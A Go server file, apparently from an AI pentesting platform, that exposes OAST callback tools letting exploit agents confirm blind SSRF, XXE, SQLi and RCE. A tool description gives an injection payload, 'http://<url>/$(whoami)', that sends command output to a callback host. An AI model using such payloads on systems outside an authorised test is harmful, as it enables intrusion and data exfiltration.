package server

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"

	acperm "github.com/Autumn-27/norma/permission"
	actool "github.com/Autumn-27/norma/tool"
)

// OAST (out-of-band application security testing) callback store: agents mint
// a unique token URL and poll it to confirm blind callbacks (SSRF, blind XXE,
// blind SQLi/RCE, DNS/HTTP exfil). Hits are kept in memory for the process
// lifetime, bounded per token.
type oastHit struct {
	At       string            `json:"at"`
	Method   string            `json:"method"`
	Path     string            `json:"path"`
	Query    string            `json:"query,omitempty"`
	RemoteIP string            `json:"remote_ip"`
	Headers  map[string]string `json:"headers,omitempty"`
	Body     string            `json:"body,omitempty"`
}

type oastStore struct {
	mu   sync.Mutex
	hits map[string][]oastHit
}

func newOASTStore() *oastStore { return &oastStore{hits: map[string][]oastHit{}} }

const oastMaxHitsPerToken = 200

// oastPublicURL resolves the externally reachable base URL for callback URLs:
// setting oast_public_url, else env ARTEX_OAST_PUBLIC_URL, else empty.
func (s *Server) oastPublicURL() string {
	if s.m != nil && s.m.pg != nil {
		if v, _, _ := s.m.pg.GetSetting("oast_public_url"); strings.TrimSpace(v) != "" {
			return strings.TrimRight(strings.TrimSpace(v), "/")
		}
	}
	return strings.TrimRight(strings.TrimSpace(os.Getenv("ARTEX_OAST_PUBLIC_URL")), "/")
}

// oastCallback records one callback and answers 200. Public (no JWT): target
// systems must be able to reach it.
func (s *Server) oastCallback(w http.ResponseWriter, r *http.Request) {
	tok := strings.TrimPrefix(r.URL.Path, "/api/oast/cb/")
	if i := strings.IndexByte(tok, '/'); i >= 0 {
		tok = tok[:i]
	}
	tok = strings.TrimSpace(tok)
	if tok == "" {
		w.WriteHeader(http.StatusOK)
		return
	}
	body, _ := io.ReadAll(io.LimitReader(r.Body, 4096))
	hdrs := map[string]string{}
	for _, k := range []string{"User-Agent", "Content-Type", "X-Forwarded-For", "Referer", "Accept"} {
		if v := r.Header.Get(k); v != "" {
			hdrs[k] = v
		}
	}
	hit := oastHit{
		At: time.Now().UTC().Format(time.RFC3339), Method: r.Method, Path: r.URL.Path,
		Query: r.URL.RawQuery, RemoteIP: r.RemoteAddr, Headers: hdrs, Body: string(body),
	}
	if s.oast != nil {
		s.oast.mu.Lock()
		list := s.oast.hits[tok]
		if len(list) >= oastMaxHitsPerToken {
			list = list[1:]
		}
		s.oast.hits[tok] = append(list, hit)
		s.oast.mu.Unlock()
	}
	w.Header().Set("Content-Type", "text/plain")
	_, _ = w.Write([]byte("ok"))
}

func (s *Server) newOASTToken() string {
	b := make([]byte, 12)
	if _, err := rand.Read(b); err != nil {
		return "t" + time.Now().UTC().Format("150405") + "x"
	}
	return hex.EncodeToString(b)
}

// oastTools exposes oast_new / oast_poll to agents. Both are host tools bound
// to execution agents (worker/pentest/exploit/planner) via seeds.
func (s *Server) oastTools() []actool.CoreTool {
	allow := func(context.Context, json.RawMessage, acperm.Context) acperm.Decision { return acperm.Allowed() }
	ro := func(json.RawMessage) bool { return true }
	newTool := actool.Build(actool.Spec{
		Name:        "oast_new",
		Description: "Mint a unique OAST callback URL (HTTP) for out-of-band confirmation: use the returned URL in blind SSRF/XXE/SQLi/RCE/exfil payloads (e.g. request http://<url>/$(whoami)), then poll with oast_poll. Requires the operator to have configured oast_public_url to this panel's externally reachable address.",
		Schema: map[string]any{
			"type": "object",
			"properties": map[string]any{
				"label": map[string]any{"type": "string", "description": "optional label to remember what this token is for"},
			},
		},
		ReadOnly:    ro,
		Permissions: allow,
		Run: func(_ context.Context, in json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			base := s.oastPublicURL()
			if base == "" {
				return actool.Errorf("oast_public_url is not configured: ask the operator to set settings key oast_public_url (or env ARTEX_OAST_PUBLIC_URL) to this panel's externally reachable base URL, e.g. https://panel.example.com"), nil
			}
			tok := s.newOASTToken()
			out, _ := json.Marshal(map[string]any{
				"token": tok,
				"url":   base + "/api/oast/cb/" + tok,
				"note":  "place this URL in the blind payload, then call oast_poll with the token; callbacks appear there",
			})
			return actool.Text(string(out)), nil
		},
	})
	pollTool := actool.Build(actool.Spec{
		Name:        "oast_poll",
		Description: "List OAST callbacks received for a token minted by oast_new. Returns hits (time, method, path, query, remote_ip, headers, body) — ownership of the token proves the blind callback reached this platform.",
		Schema: map[string]any{
			"type": "object",
			"properties": map[string]any{
				"token": map[string]any{"type": "string", "description": "token returned by oast_new"},
				"limit": map[string]any{"type": "integer", "description": "max hits to return, default 20"},
			},
			"required": []any{"token"},
		},
		ReadOnly:    ro,
		Permissions: allow,
		Run: func(_ context.Context, in json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var a struct {
				Token string `json:"token"`
				Limit int    `json:"limit"`
			}
			_ = json.Unmarshal(in, &a)
			a.Token = strings.TrimSpace(a.Token)
			if a.Token == "" {
				return actool.Errorf("token is required"), nil
			}
			if a.Limit <= 0 || a.Limit > 100 {
				a.Limit = 20
			}
			var hits []oastHit
			if s.oast != nil {
				s.oast.mu.Lock()
				list := s.oast.hits[a.Token]
				if len(list) > a.Limit {
					list = list[len(list)-a.Limit:]
				}
				hits = append(hits, list...)
				s.oast.mu.Unlock()
			}
			out, _ := json.Marshal(map[string]any{"token": a.Token, "count": len(hits), "hits": hits})
			return actool.Text(string(out)), nil
		},
	})
	return []actool.CoreTool{newTool, pollTool}
}
